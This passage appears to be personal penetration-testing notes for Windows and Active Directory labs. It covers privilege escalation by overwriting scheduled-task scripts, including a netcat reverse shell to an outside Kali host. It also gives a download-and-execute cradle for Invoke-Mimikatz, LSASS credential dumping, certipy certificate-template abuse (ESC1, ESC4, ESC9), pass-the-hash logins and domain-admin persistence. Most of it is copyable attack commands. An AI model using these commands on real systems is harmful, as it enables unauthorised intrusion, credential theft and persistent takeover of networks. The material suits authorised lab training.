`M` means Modify. or `W` modify

Therefore, we can overwrite a PowerShell script that will later execute with SYSTEM privileges.

check current username
```
whoami
```
add ourself to administrators
```
echo 'net localgroup administrators <current username> /add' > C:\ProgramData\BackupSvc\decoy-web.ps1
```
Check : 
```
cat C:\\ProgramData\\BackupSvc\\decoy-web.ps1
```

restart pc
```
Restart-Computer
```

After restart , we can check if we get `pwned!` or not :
```
netexec smb iplist -u <username> -p <pass>
```

Now that `<username>` has local administrator access, we can inspect other user profiles.
Enumerate the complete profile tree.
```
tree /a /f C:\Users
```
The important profile is:
```
C:\Users\svc_backup
```

OR 

Now dump hash's


##### ==🔴Method 2 (Preferred) :==

first we enumerate : 
switch to powershell
```
powershell
```
run : 
```
Get-ScheduledTask | ft TaskName,TaskPath,State
```

from here we will "not" choose tasks with default path of `\Microsoft\Windows`
we will see for other vulnerable paths
for ex. 
```
vulntask                                             \              
```
now we enumerate more on the task we found 
```
schtasks /query /fo LIST /v /tn <TASK NAME>
```
from here look for path of task and other details : 
```
Next Run Time:                        N/A (n/A : we can run it whenever we want)
Task To Run:                          C:\tasks\schtask.bat 
Scheduled Task State:                 Enabled
Run As User:                          taskusr1
Schedule Type:                        At system start up
```

now we have to check if we have write permission on the task file location or not 
```
icacls C:\tasks\schtask.bat 
```
or
switch to PowerShell : 
```
powershell
```
run : 
```
Get-Acl -Path "C:\tasks\schtask.bat" | fl
```

if users have full access :
now in this scheduled task well add a new line for our reverse shell or use netcat
Start a listener on Kali and then append a line
```
>    # to replace the contents of the file
>>   # to append / add new lines in bottom
```

```
echo c:\tools\nc64.exe -e cmd.exe 192.168.163.199 4444 > C:\tasks\schtask.bat
or 
echo <path_for_reverse_shell> >> <path_for_script.ps1> 
```
check : 
```
type C:\tasks\schtask.bat
```
first well start our listener on kali 
```
rlwrap -f . nc -lvnp 4444
```

now if it says the scheduled task is made run on startup 
if we have the permission to restart/run the task we could do : 
```
schtasks /run /tn vulntask
```
or 
you can restart the windows vm if we have permission 
```
shutdown -r
```
we will get shell back
### ==🔵local accounts==

Once you login to any user on any machine 
check for local accounts also present on that machine : 
Remember that local accounts and domain accounts are different authentication identities.

This displays local accounts :
```
net user
```
This displays domain accounts :
```
net user /domain
```

Test local authentication
On Kali , test the known local password::
```
netexec smb ips -u <local username> -p <passwrds> --local-auth
```
CLIENT-1 returns `Pwn3d`.
This confirms `<local username>` is a local administrator on CLIENT-1.

### ==🔵Dump LSASS memory with Mimikatz (prefer remote dump)==

Download from
```
https://github.com/ParrotSec/mimikatz
```
choose correct version `32/x86bit` or `64bit`

on kali : 
```
wget https://raw.githubusercontent.com/samratashok/nishang/refs/heads/master/Gather/Invoke-Mimikatz.ps1
```
then start server :
```
python3 -m http.server 80
```

if in cmd : 
```
powershell.exe -c "wget -useb <KALI IP>/Invoke-Mimikatz.ps1 | iex; Invoke-Mimikatz"
```


open CMD as admin (or if you have a reverse shell as admin or system)
```
.\mimikatz.exe
privilege::debug
token::elevate


lsadump::lsa /patch
lsadump::sam
lsadump::secrets
sekurlsa::logonpasswords
sekurlsa::logonpasswords /full
```
Dump credentials of currently logged-in users:
```
sekurlsa::logonPasswords
```

now we find credentials of user `<USERNAME>` which is in memory , which is logged in 
We confirm he's a Domain Admin by searching his username in BloodHound:
we copy the NTLM hash 
```
NTLM : 3a2a7de01dfa4cb74a0f3dedcc8c75bd
```


### ==🔵AD CS :==

==🟢LOOK IN BLOODHOUND IF THE USER HAS ANY ROUTE TO THE `CA` i.e certificate authority or in outbound object control==

==🔴Update all `certipy` in commands to : `certipy-ad`==
https://github.com/ly4k/Certipy/wiki/05-%E2%80%90-Usage
##### ==🔴Look for all of the templates :==
```
certipy-ad find -u <USERNAME>@<DOMAIN NAME EX.test.local> -p '<PASSWORD>' -dc-ip <DC IP> -text -output certs
```
##### ==🔴then Filter :==
It goes through the entire template and then only look for `enrollment rights` i.e which users and groups can manipulate the templates and abuse it to some extent i.e where the typical vulnerabilities lie
these are the types of users or objects we would have to get access to abuse the templates
we're also removing these groups from our results `"Enterprise Admins|Domain Admins|Domain Controllers"` because they obviously already have access

```
cat -n certs_Certipy.txt | grep -iC4 'enrollment rights' | grep -viE "Enterprise Admins|Domain Admins|Domain Controllers" | fgrep -i '\'
```

==🔴LOOK FOR THE SECOND COLUMN WHERE IT SAYS "ENROLLNMENT RIGHTS"
those are your target users/groups
Now our aim is to get access to those users/groups==
Search for those names from owned users in bloodhound
certipy will show the display name of those users and not their actual names (remeber when looking those users up in bloodhound

##### ==🔴Find vulnerabilities in ADCS (CAN DIRECTLY START FROM HERE):==
Find vulnerabilities for a particular user :
```
certipy-ad find -u <USERNAME>@<DOMAIN NAME EX.test.local> -p '<PASSWORD>' -dc-ip <DC IP> -vulnerable -stdout
```
OR IF YOU HAVE HASHES INSTEAD OF PASSWORD :
```
certipy-ad find \
  -u '<USERNAME>@<DOMAIN NAME EX.test.local>' \
  -hashes '<NT_HASH>' \
  -dc-ip "<DC IP>" \
  -stdout -vulnerable
```
it will tell the Vulnerabilities ex. ESC1

From the output from here note these things , we will be using these details later :
```
DNS Name           : dc.sequel.htb  #we will need FQDN fully qualified domain name

CA Name            : sequel-DC-CA

Template Name      : UserAuthentication
```

As per the Vulnerabilities number ex. ESC1, search here for the exploit : 
https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation

==🔴In all the command use `certipy-ad` instead of only `certipy` in the starting==
##### ==🔴ESC1 :==

**Request the certificate for the target user**
```
certipy-ad req \
    -u '<USERNAME>@<DOMAIN NAME EX.test.local>' -p '<PASSWORD>' \
    -dc-ip '<DC IP>' -target '<DNS Name FROM PREVIOUS OUTPUT>' \
    -ca '<CA Name FROM PREVIOUS OUTPUT>' -template '<Template Name FROM OUTPUT>' \
    -upn 'administrator@<DOMAIN NAME EX.test.local>'
```
- `-u 'attacker@corp.local' -p 'Passw0rd!'`: Credentials of the user performing the request.
- `-dc-ip '10.0.0.100'`: IP address of a Domain Controller for DNS lookups if needed.
- `-target 'CA.CORP.LOCAL' -ca 'CORP-CA'`: Specifies the target CA name and its DNS/hostname.
- `-template 'VulnTemplate'`: The ESC1 vulnerable template.
- `-upn 'administrator@corp.local'`: The UPN of the target user to be embedded in the certificate's SAN.

**Authenticate using the obtained certificate.**
```
certipy-ad auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```
then pass the hash

##### ==🔴ESC4 :==

**Step 1: Modify the template to a vulnerable state (to ESC1).**
```
certipy-ad template \
    -u '<USERNAME>@<DOMAIN NAME>' -p '<PASSWORD>' \
    -dc-ip '<DC IP>' -template '<TEMPLATE NAME>' \
    -write-default-configuration
```
`Are you sure you want to apply these changes to 'SecureFiles'? (y/N): y`
`-hashes 3b181b914e7a9d5508ea1e20bc2b7fce`

**Step 2: Request a domain administrator certificate using the modified template.**
```
certipy-ad req \
    -u '<USERNAME>@<DOMAIN NAME>' -p '<PASSWORD>' \
    -dc-ip '<DC IP>' -target '<DNS Name>' \
    -ca '<CA Name>' -template '<TEMPLATE NAME>' \
    -upn 'administrator@<DOMAIN NAME>'
```
`-hashes 3b181b914e7a9d5508ea1e20bc2b7fce`

**Step 3: Authenticate using the obtained certificate.**
```
certipy-ad auth -pfx 'administrator.pfx' -dc-ip '<DC IP>'
```

you will get administrator hash now login using evilwinrm
```
evil-winrm -u administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff -i dc01.sequel.htb
```

##### ==🔴ESC9 :==

Attacker (`attacker@corp.local`) has `GenericWrite` permission over a "victim" account (`victim@corp.local`). The `victim` account can enroll in the ESC9 "VulnTemplate". The target for impersonation is `administrator@corp.local`.

**Step 1: (Optional - for restoration) Read initial UPN of the victim account.**
```
certipy-ad account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```
use `-p 'Passw0rd!'` instead of `-hashes '<NT_HASH>'` if you have the password

**Step 2: Update the victim account's UPN to the target administrator's `sAMAccountName`.**
```
certipy-ad account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user '<VICTIM USERNAME>' update
```
Now, the `victim` account has its UPN temporarily set to `administrator`.

**Step 3: (Optional - If needed) Obtain credentials for the "victim" account (e.g., via Shadow Credentials).**
```
certipy-ad shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Step 4: Request a certificate as the "victim" user from the ESC9 template.**
```
certipy-ad req \
	-u '<VICTIM USERNAME>@<DOMAIN NAME>' \
	-hashes '<VICTIM_NT_HASH>' \
    -dc-ip '<DC IP>' \
    -target '<DNS Name>' -ca '<CA Name>' \
    -template '<Template Name>'
    -upn 'administrator@<DOMAIN NAME>'
```
- enter the `DNS Name : DC01.certified.htb`
- enter the `CA Name  : certified-DC01-CA`
- enter the `Template Name : CertifiedAuthentication` from your initial enumeration where you first found out that it's vulnerable to ESC9.
The certificate is saved to `administrator.pfx`.

**Step 5: Revert the "victim" account's UPN.** To clean up, the attacker changes the victim's UPN back to its original value.
```
certipy-ad account \
    -u '<ATTCKER USERNAME>@<DOMAIN NAME>' -p '<ATTCKER PASSWORD>' \
    -dc-ip '<DC IP>' -upn '<VICTIM USERNAME>@corp.local' \
    -user '<VICTIM USERNAME>' update
```
or `-hashes '<NT HASH>'`

**Step 6: Authenticate as the target administrator.**
```
certipy-ad auth \
    -dc-ip '<DC IP>' -pfx 'administrator.pfx' \
    -username 'administrator' -domain '<DOMAIN NAME>'
```
now we will get administrator hash


now you can use it to login
Use the recovered NT hash with Evil-WinRM:
```
evil-winrm -i 10.129.77.71 \
  -u 'Administrator' \
  -H '0d5b49608bbce1751f708748f67e2d34'
```

##### ==🔴Forge certificate:==
```
certipy req -u 'test@test.local' -p 'test' -dc-ip '10.0.0.100' -target 'CA.TEST.LOCAL' -ca 'TEST-CA' -template 'UserTemplate' -upn 'Administrator@corp.local'
```

##### ==🔴Get hash for specific user:==

```
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

get shell with psexec next

### ==🔵error : `KRB_AP_ERR_SKEW(Clock skew too great)`==

The **`KRB_AP_ERR_SKEW` (Clock skew too great)** error in Active Directory (AD) Kerberos occurs when the time difference between the client machine and the Domain Controller (DC) exceeds the default allowed threshold of 5 minutes
Kerberos relies on timestamps inside tickets to prevent replay attacks; if the clocks drift apart by more than 5 minutes, the Key Distribution Center (KDC) rejects the authentication request.

Synchronize your system clock with the Domain Controller :

**Linux :**
Stop auto NTP :
```
sudo timedatectl set-ntp off
```
Sync time directly with the DC IP : 
```
sudo ntpdate -u <Domain_Controller_IP>
```
or 
```
sudo rdate -n <Domain_Controller_IP>
```

**Windows Client/Server:**
Force a domain time sync: 
```
w32tm /resync
```
Check time status: 
```
w32tm /query /status
```

### ==🔵Resource-Based Constrained Delegation - RBCD : ==

## ==🟢Maintaining Access (Persistence) :==

#### ==🔵Add new user to domain admin group on DC==

This is enough :

On the DC : 
Create a new domain account under our control:
```cmd
net user <new username> <new password> /add /domain
```

Verify it exists in the domain:

```cmd
net user <new username> /domain
```






